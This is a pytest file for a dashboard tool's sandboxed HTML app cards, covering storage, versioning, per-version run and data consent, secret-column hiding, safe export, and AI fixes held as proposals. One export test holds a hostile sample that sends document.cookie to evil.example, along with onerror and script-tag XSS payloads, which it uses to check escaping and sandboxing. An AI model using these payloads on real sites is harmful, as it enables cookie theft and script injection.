"""Web app cards of a dashboard (P4, docs/dash-contract.md "Web app cards"): storage and versions, this PC's
agreement per version, rows only after a second agreement, and an exported page that runs an app only in its sandboxed
frame, without rows."""
import io
import json
import re
import zipfile

import duckdb
import pytest

from askdb import backends, basis, dash_apps, dash_fs, htmlapp
from askdb.config import Project
from test_board import answer, seed
from test_web import POST, client, post
from test_wiki import CHOICE, READY

BASE = "/api/projects/shop"
DASH = BASE + "/dash"
FRAME = {"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Dest": "iframe"}
APP = ("<!doctype html><html lang='ko'><head><title>매출 보기</title></head><body><h1 id=t>앱</h1>"
       "<script>document.getElementById('t').textContent = JSON.stringify(window.ASKDB_DATA || null);</script></body></html>")
MARK = 'Object.defineProperty(window,"ASKDB_DATA"'
SECRET_SQL = "SELECT region, sum(amount) AS total, 'a@b.c' AS password FROM sales GROUP BY region ORDER BY region"


@pytest.fixture
def project(tmp_path):
    p = Project(tmp_path / "ws" / "shop")
    p.init()
    con = duckdb.connect(str(p.warehouse))
    con.execute("CREATE TABLE sales AS SELECT * FROM (VALUES ('n', 1), ('n', 2), ('s', 4)) t(region, amount)")
    con.close()
    basis.mark_data_time(p)
    return p


def new(c, title="앱 모음"):
    made = post(c, DASH + "/new", {"title": title, "folder": "", "template": "blank"})
    assert made.status_code == 201, made.text
    return made.json()["id"]


def show(c, bid):
    return c.get(f"{DASH}/b/{bid}").json()


def upload(c, text):
    return c.post(DASH + "/app-assets", content=text.encode("utf-8") if isinstance(text, str) else text,
                  headers={**POST, "Content-Type": "application/octet-stream"})


def patch(c, bid, ops):
    return post(c, f"{DASH}/b/{bid}", {"sha": show(c, bid)["sha"], "ops": ops}, method="PATCH")


def add_app(c, bid, text=APP, title="매출 앱", **more):
    asset = upload(c, text).json()["asset"]
    done = patch(c, bid, [{"op": "app.new", "asset": asset, "title": title, **more}])
    assert done.status_code == 200, done.text
    return [x for x in done.json()["dashboard"]["cards"] if x["type"] == "app"][-1]


def app_url(bid, card):
    return f"{DASH}/b/{bid}/cards/{card['id']}/app"


# --- storage ---------------------------------------------------------------------------------------------------------

def test_a_source_is_stored_once_by_its_hash_and_capped(project):
    with client(project.root.parent) as c:
        one, two = upload(c, APP), upload(c, APP)
        assert one.status_code == two.status_code == 201
        assert one.json()["asset"] == two.json()["asset"] and re.fullmatch(r"[0-9a-f]{20}\.html", one.json()["asset"])
        assert one.json()["bytes"] == len(APP.encode()) and one.json()["scan"]["too_big"] is False
        assert len(list((project.root / "dashboards" / "assets").glob("*.html"))) == 1
        big = upload(c, "<p>" + "x" * htmlapp.MAX_APP + "</p>")
        assert big.status_code == 413
        assert upload(c, "   ").status_code == 400
        got = c.get(f"{DASH}/app-assets/{one.json()['asset']}").json()
        assert got["source"] == APP
        assert c.get(f"{DASH}/app-assets/..%2Fx.html").status_code == 404
        assert c.get(f"{DASH}/app-assets/{'0' * 20}.png").status_code == 404


def test_the_card_its_versions_and_their_cap(project):
    with client(project.root.parent) as c:
        bid = new(c)
        card = add_app(c, bid, description="지역별 매출을 봅니다")
        assert card["title"] == "매출 앱" and card["description"] == "지역별 매출을 봅니다" and (card["w"], card["h"]) == (12, 5)
        assert len(card["versions"]) == 1 and card["versions"][0]["by"] == "person" and card["current"] == card["versions"][0]["asset"]
        assert "source" not in json.dumps(show(c, bid))  # the page shape never carries a source
        first = card["current"]
        # the same source again is no new version
        assert patch(c, bid, [{"op": "app.version", "id": card["id"], "asset": first}]).status_code == 200
        assert len(dash_fs.find(project, bid)["_doc"]["cards"][0]["versions"]) == 1
        for number in range(22):
            asset = upload(c, APP.replace("앱</h1>", f"앱 {number}</h1>")).json()["asset"]
            assert patch(c, bid, [{"op": "app.version", "id": card["id"], "asset": asset, "note": f"v{number}"}]).status_code == 200
        stored = dash_fs.find(project, bid)["_doc"]["cards"][0]
        assert len(stored["versions"]) == dash_apps.MAX_VERSIONS and stored["versions"][-1]["note"] == "v21"
        assert stored["current"] == stored["versions"][-1]["asset"] and first not in [v["asset"] for v in stored["versions"]]
        # the oldest that dropped off is an unused file the trash lists
        assert first in [u["asset"] for u in c.get(DASH + "/trash").json()["unused"]]
        old = stored["versions"][0]["asset"]
        assert patch(c, bid, [{"op": "app.restore", "id": card["id"], "asset": old}]).status_code == 200
        stored = dash_fs.find(project, bid)["_doc"]["cards"][0]
        assert stored["current"] == old and "되돌림" in stored["versions"][-1]["note"]
        assert patch(c, bid, [{"op": "app.restore", "id": card["id"], "asset": first}]).status_code == 404
        assert patch(c, bid, [{"op": "app.version", "id": card["id"], "asset": "0" * 20 + ".html"}]).status_code == 404
        assert patch(c, bid, [{"op": "app.info", "id": card["id"], "title": "새 이름", "description": "d" * 301}]).status_code == 400
        assert patch(c, bid, [{"op": "app.info", "id": card["id"], "title": "새 이름"}]).status_code == 200
        assert c.get(app_url(bid, card)).json()["title"] == "새 이름"


def test_copies_bindings_and_the_six_app_cap(project):
    cid, eid = seed(project, answer())
    with client(project.root.parent) as c:
        bid = new(c)
        query = post(c, f"{DASH}/b/{bid}/cards", {"chat": cid, "entry": eid, "view": "table"}).json()["id"]
        card = add_app(c, bid)
        assert patch(c, bid, [{"op": "app.data", "id": card["id"], "data": [card["id"]]}]).status_code == 400  # apps are not data
        assert patch(c, bid, [{"op": "app.data", "id": card["id"], "data": ["d0000000000"]}]).status_code == 400
        assert patch(c, bid, [{"op": "app.data", "id": card["id"], "data": [query]}]).status_code == 200
        done = patch(c, bid, [{"op": "app.copy", "id": card["id"]}]).json()["dashboard"]["cards"]
        twin = done[2]
        assert twin["type"] == "app" and twin["title"] == "매출 앱 (복제)" and twin["id"] != card["id"]
        assert twin["data"] == [query] and twin["versions"] == done[1]["versions"]
        for _ in range(4):
            assert patch(c, bid, [{"op": "app.copy", "id": card["id"]}]).status_code == 200
        full = patch(c, bid, [{"op": "app.copy", "id": card["id"]}])
        assert full.status_code == 409 and full.json()["code"] == "full"
        refused = upload(c, APP + " ")
        assert patch(c, bid, [{"op": "app.new", "asset": refused.json()["asset"], "title": "일곱째"}]).status_code == 409
        # a duplicated dashboard binds its own copies
        twin_dash = post(c, DASH + "/duplicate", {"id": bid}).json()["id"]
        cards = dash_fs.find(project, twin_dash)["_doc"]["cards"]
        assert cards[1]["data"] == [cards[0]["id"]] and cards[0]["id"] != query


def test_a_chat_app_block_is_pinned_from_the_stored_answer(project):
    text = f"계산기입니다.\n\n```html\n{APP}\n```\n"
    cid, eid = seed(project, answer(text=text))
    with client(project.root.parent) as c:
        bid = new(c)
        made = post(c, f"{DASH}/b/{bid}/apps", {"chat": cid, "entry": eid, "n": 0, "source": "<script>evil()</script>"})
        assert made.status_code == 201, made.text
        assert made.json()["title"] == "매출 보기"  # the page's own <title>
        card = dash_fs.find(project, bid)["_doc"]["cards"][0]
        assert card["from"] == {"chat": cid, "entry": eid, "n": 0} and card["versions"][0]["by"] == "chat"
        assert dash_apps.source_of(project, card["current"]) == APP  # from the answer, never from the request
        assert post(c, f"{DASH}/b/{bid}/apps", {"chat": cid, "entry": eid, "n": 1}).status_code == 404
        assert post(c, f"{DASH}/b/{bid}/apps", {"chat": cid, "entry": eid, "n": "0"}).status_code == 400


# --- running: this PC's agreement, per version --------------------------------------------------------------------------

def test_an_app_runs_only_framed_and_only_the_agreed_version(project):
    with client(project.root.parent) as c:
        bid = new(c)
        card = add_app(c, bid)
        url, v = app_url(bid, card), card["current"]
        described = c.get(url).json()
        assert described["consent"] == {"run": False, "data": False} and "source" not in described
        assert c.get(url + "?source=1").json()["source"] == APP
        refused = c.get(f"{url}/run?v={v}", headers=FRAME)
        assert refused.status_code == 409 and refused.json()["code"] == "consent"
        assert "sandbox" not in refused.headers["content-security-policy"].split("frame-ancestors")[0]
        assert post(c, url + "/consent", {"v": "0" * 20 + ".html"}).status_code == 409
        assert post(c, url + "/consent", {"v": v, "data": True}).status_code == 400  # nothing bound
        assert post(c, url + "/consent", {"v": v}).json() == {"run": True, "data": False}
        ran = c.get(f"{url}/run?v={v}", headers=FRAME)
        assert ran.status_code == 200
        for key, value in htmlapp.RUN_HEADERS.items():
            assert ran.headers[key.lower()] == value, key
        assert ran.text.startswith("<!doctype html><meta charset=\"utf-8\"><script>(function(){") and MARK not in ran.text
        assert c.get(f"{url}/run?v={v}", headers={**FRAME, "Sec-Fetch-Dest": "document"}).status_code == 403
        assert c.get(f"{url}/run?v=other.html", headers=FRAME).status_code == 409
        bare = c.get(f"{url}/run?v={v}", headers={"Sec-Fetch-Site": "same-origin"})
        assert bare.status_code == 403 and bare.json()["code"] == "not_framed"
        # a new version is dead again until agreed
        asset = upload(c, APP.replace("앱</h1>", "앱 2</h1>")).json()["asset"]
        patch(c, bid, [{"op": "app.version", "id": card["id"], "asset": asset}])
        assert c.get(url).json()["consent"]["run"] is False
        assert c.get(f"{url}/run?v={asset}", headers=FRAME).status_code == 409
        assert c.get(f"{url}/run?v={v}", headers=FRAME).status_code == 409  # the old one is no longer current
        post(c, url + "/consent", {"v": asset})
        assert c.get(f"{url}/run?v={asset}", headers=FRAME).status_code == 200
        assert post(c, url + "/consent", method="DELETE").status_code == 200
        assert c.get(f"{url}/run?v={asset}", headers=FRAME).status_code == 409
        # the agreement is this PC's: under local/, never in the dashboard file
        assert (project.local / "dash-consent.json").is_file()
        assert "consent" not in dash_fs.find(project, bid)["_raw"].decode()
        # the dead preview has no script and its own sandbox
        dead = c.get(url + "/preview")
        assert dead.status_code == 200 and dead.headers["content-security-policy"].endswith("; sandbox")
        assert "script-src" not in dead.headers["content-security-policy"]
        file = c.get(url + "/file")
        assert "attachment" in file.headers["content-disposition"] and htmlapp.FILE_POLICY in file.text


def test_rows_go_in_only_after_a_data_agreement_for_this_version_and_these_cards(project):
    cid, eid = seed(project, answer(sql=SECRET_SQL, result={"columns": ["region", "total", "password"],
                                                            "rows": [["n", 3, "a@b.c"], ["s", 4, "a@b.c"]]}, chart=False))
    with client(project.root.parent) as c:
        bid = new(c)
        query = post(c, f"{DASH}/b/{bid}/cards", {"chat": cid, "entry": eid, "view": "table"}).json()["id"]
        post(c, f"{DASH}/b/{bid}/refresh", {})
        card = add_app(c, bid)
        url, v = app_url(bid, card), card["current"]
        patch(c, bid, [{"op": "app.data", "id": card["id"], "data": [query]}])
        assert c.get(url).json()["data"] == [{"id": query, "title": "지역별 매출은?", "view": "table"}]
        post(c, url + "/consent", {"v": v})
        plain = c.get(f"{url}/run?v={v}&data=1", headers=FRAME).text
        assert MARK not in plain  # ran, but no rows without the second yes
        assert post(c, url + "/consent", {"v": v, "data": True}).json() == {"run": True, "data": True}
        assert MARK not in c.get(f"{url}/run?v={v}", headers=FRAME).text  # rows only when the frame asks with data=1
        page = c.get(f"{url}/run?v={v}&data=1", headers=FRAME).text
        blob = json.loads(re.search(r"\}\)\((\{.*?\})\)\}\);</script>", page)[1])
        item = blob["cards"][query]
        assert item["columns"] == ["region", "total", "password"] and item["rows"][0][:2] == ["n", 3]
        assert item["rows"][0][2] == htmlapp.HIDDEN and "a@b.c" not in page  # a secret column is hidden whole
        assert blob["columns"] == item["columns"] and blob["rows"] == item["rows"]  # the chat's shape too
        assert "SELECT" not in page
        # another set of bound cards needs a new agreement
        patch(c, bid, [{"op": "app.data", "id": card["id"], "data": []}])
        assert c.get(url).json()["consent"] == {"run": True, "data": False}
        assert MARK not in c.get(f"{url}/run?v={v}&data=1", headers=FRAME).text


def test_the_snapshot_is_capped_in_rows_and_bytes(project, monkeypatch):
    rows = [["n" * 50, i] for i in range(9000)]
    cid, eid = seed(project, answer(result={"columns": ["region", "total"], "rows": rows[:3]}, chart=False))
    with client(project.root.parent) as c:
        bid = new(c)
        query = post(c, f"{DASH}/b/{bid}/cards", {"chat": cid, "entry": eid, "view": "table"}).json()["id"]
        card = add_app(c, bid)
        patch(c, bid, [{"op": "app.data", "id": card["id"], "data": [query]}])
    from askdb import dashboard
    monkeypatch.setattr(dashboard, "view", lambda p, q: {"state": "ok", "synced_at": "t",
                                                          "result": {"columns": ["region", "total"], "rows": rows}})
    doc = dash_fs.find(project, bid)["_doc"]
    blob = dash_apps.snapshot(project, doc, doc["cards"][1])
    item = blob["cards"][query]
    assert item["truncated"] is True and len(item["rows"]) < len(rows)
    assert len(json.dumps(item["rows"], ensure_ascii=False).encode()) <= htmlapp.MAX_DATA + 2 * len(item["rows"])
    assert len(item["rows"]) <= htmlapp.MAX_DATA_ROWS


# --- never run where nobody agreed -------------------------------------------------------------------------------------

def test_an_exported_app_runs_only_in_its_sandboxed_frame(project):
    hostile = ("<!doctype html><title>x</title><script>fetch('https://evil.example/'+document.cookie)</script>"
               "<img src=x onerror=alert(1)>")
    with client(project.root.parent) as c:
        bid = new(c)
        card = add_app(c, bid, hostile, title="<script>alert('t')</script>", description="<img src=x onerror=alert(2)>")
        unagreed = c.get(f"{DASH}/b/{bid}/export.html").text  # never agreed on this PC: code only
        assert "<iframe" not in unagreed and "<script" not in unagreed and "script-src &#x27;none&#x27;" in unagreed
        assert "&lt;script&gt;" in unagreed or "evil.example" in unagreed
        assert post(c, app_url(bid, card) + "/consent", {"v": card["current"]}).status_code == 200
        html = c.get(f"{DASH}/b/{bid}/export.html")
        assert html.status_code == 200
        text = html.text
        # The app is in the page only inside its frame's srcdoc (escaped) and its 코드 보기; it never runs in the page.
        outside = re.sub(r'srcdoc="[^"]*"', "", text)
        assert "<script>fetch" not in outside and "<img src=x" not in outside and "<script>alert" not in outside
        assert len(re.findall(r"<iframe ", text)) == 1 and 'sandbox="allow-scripts allow-forms"' in text
        prefetch = '<meta http-equiv="x-dns-prefetch-control" content="off">'
        assert prefetch in outside and "x-dns-prefetch-control&quot; content=&quot;off" in text  # the frame's too
        assert "allow-same-origin" not in text and "connect-src &#x27;none&#x27;" in text
        assert re.findall(r"<script[ >]", outside) == ["<script "]  # the page's own resize handler, with its nonce
        assert '<details class="fx-code"><summary>코드 보기</summary>' in text and "&lt;img src=x onerror=alert(2)&gt;" in text
        for kind, member in (("xlsx", "xl/sharedStrings.xml"), ("pptx", "ppt/slides/slide2.xml")):
            got = c.get(f"{DASH}/b/{bid}/export.{kind}")
            assert got.status_code == 200
            body = zipfile.ZipFile(io.BytesIO(got.content)).read(member).decode()
            assert "evil.example" not in body and "onerror" not in body.replace("onerror=alert(2)", "")
            assert "격리된 칸에서 실행" in body


def test_the_scan_names_what_will_not_work(project):
    found = dash_apps.scan("<!doctype html><link rel=preconnect href=//x.example><script src='https://cdn.example/a.js'></script>"
                           "<script>fetch('/x'); localStorage.a=1; alert(1); top.location='y'; new Worker('w.js')</script>"
                           "<meta http-equiv=refresh content=0><form action=/z></form>")
    codes = {w["code"] for w in found["warnings"]}
    assert codes >= {"external", "network", "storage", "popup", "navigate", "frame", "meta", "worker", "form"}
    assert dash_apps.scan(APP)["warnings"] == []
    assert dash_apps.scan("x" * (htmlapp.MAX_APP + 1))["too_big"] is True


# --- the AI: a proposal, never applied by itself ------------------------------------------------------------------------

FIXED = "<!doctype html><html><body><h1>고친 앱</h1><script>1</script></body></html>"


@pytest.fixture
def model(monkeypatch):
    calls = []

    async def complete(choice, prompt, root, max_tokens=4000, loose=False):
        calls.append(prompt)
        return f"고쳤습니다.\n\n```html\n{FIXED}\n```\n"

    monkeypatch.setattr(backends, "complete", complete)
    monkeypatch.setattr(backends, "current", lambda: ({}, CHOICE, READY))
    return calls


def test_an_ai_fix_is_a_proposal_until_saved_and_then_needs_a_new_agreement(project, model):
    cid, eid = seed(project, answer(result={"columns": ["region", "secret_rows"], "rows": [["n", 1]]}, chart=False))
    with client(project.root.parent) as c:
        bid = new(c)
        query = post(c, f"{DASH}/b/{bid}/cards", {"chat": cid, "entry": eid, "view": "table"}).json()["id"]
        post(c, f"{DASH}/b/{bid}/refresh", {})
        card = add_app(c, bid)
        patch(c, bid, [{"op": "app.data", "id": card["id"], "data": [query]}])
        url = app_url(bid, card)
        post(c, url + "/consent", {"v": card["current"]})
        before = show(c, bid)["sha"]
        made = post(c, url + "/ai", {"ask": "제목을 크게"})
        assert made.status_code == 200, made.text
        proposal = made.json()
        assert proposal["source"] == FIXED and proposal["base"] == card["current"]
        assert "제목을 크게" in model[0] and APP in model[0] and "region" in model[0] and "\"n\"" not in model[0]
        assert show(c, bid)["sha"] == before  # nothing changed on the card
        dead = c.get(f"{url}/ai/{proposal['proposal']}/preview")
        assert dead.status_code == 200 and dead.headers["content-security-policy"].endswith("; sandbox")
        for wrong in ("nope", "0" * 16):
            missing = c.get(f"{url}/ai/{wrong}/preview")
            assert missing.status_code == 404 and missing.json()["code"] == "not_found"
        assert post(c, f"{url}/ai/{proposal['proposal']}/accept", {"sha": "0" * 64}).status_code == 409
        saved = post(c, f"{url}/ai/{proposal['proposal']}/accept", {"sha": before})
        assert saved.status_code == 200, saved.text
        stored = dash_fs.find(project, bid)["_doc"]["cards"][1]
        assert stored["versions"][-1]["by"] == "ai" and dash_apps.source_of(project, stored["current"]) == FIXED
        assert c.get(url).json()["consent"]["run"] is False  # a new version runs only after a new yes
        assert post(c, f"{url}/ai/{proposal['proposal']}/accept", {"sha": saved.json()["sha"]}).status_code == 404
        assert post(c, url + "/ai", {"ask": "  "}).status_code == 400


def test_a_reply_without_a_page_is_refused(project, monkeypatch):
    async def complete(choice, prompt, root, max_tokens=4000, loose=False):
        return "할 수 없습니다."

    monkeypatch.setattr(backends, "complete", complete)
    monkeypatch.setattr(backends, "current", lambda: ({}, CHOICE, READY))
    with client(project.root.parent) as c:
        bid = new(c)
        card = add_app(c, bid)
        got = post(c, app_url(bid, card) + "/ai", {"ask": "고쳐"})
        assert got.status_code == 422 and got.json()["code"] == "reply"


def test_the_run_route_adds_the_fit_script_only_for_an_id_askdb_makes(project):
    with client(project.root.parent) as c:
        bid = new(c)
        card = add_app(c, bid)
        url, v = app_url(bid, card), card["current"]
        assert post(c, url + "/consent", {"v": v}).status_code == 200
        plain = c.get(f"{url}/run?v={v}", headers=FRAME).text
        fit = "Ab3dEf6hIj9lMn2p"
        framed = c.get(f"{url}/run?v={v}&fit={fit}", headers=FRAME).text
        assert htmlapp.fit_script(fit) in framed and json.dumps(fit) in framed and fit not in plain
        for bad in ("short", "x" * 65, "has space has space", "<script>" + "a" * 16, ""):
            assert c.get(f"{url}/run", headers=FRAME, params={"v": v, "fit": bad}).text == plain
